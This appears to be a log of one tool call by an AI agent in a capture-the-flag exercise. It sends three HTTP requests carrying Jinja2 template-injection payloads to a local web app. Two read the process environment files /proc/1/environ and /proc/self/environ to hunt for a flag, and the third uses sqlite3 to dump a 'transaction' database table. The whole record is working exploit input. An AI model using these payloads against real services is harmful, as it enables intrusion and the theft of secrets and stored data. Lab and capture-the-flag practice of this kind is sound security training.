# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssti_proc1_environ","params":{"packet":"GET /remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.open%28%27/proc/1/environ%27%29.read%28%29%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"SSTI 读取 PID 1 环境变量，查找 FLAG","tool_name":"do_http_request"},{"identifier":"ssti_self_environ","params":{"packet":"GET /remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.open%28%27/proc/self/environ%27%29.read%28%29%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"SSTI 读取当前进程环境变量，查找 FLAG","tool_name":"do_http_request"},{"identifier":"ssti_select_tx_bracket","params":{"packet":"GET /remind?date=%7B%7Bcycler.__init__.__globals__.__builtins__.__import__%28%27sqlite3%27%29.connect%28%27instance/database.db%27%29.execute%28%27select%20%2A%20from%20%5Btransaction%5D%27%29.fetchall%28%29%7D%7D HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.axUajA.VLaxIdXSPt-XkjVn2h3xvzy2OIo\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"SSTI 用方括号引用 transaction 表并取全部行","tool_name":"do_http_request"}],"identifier":"ssti_proc_environ_and_tx"}
```

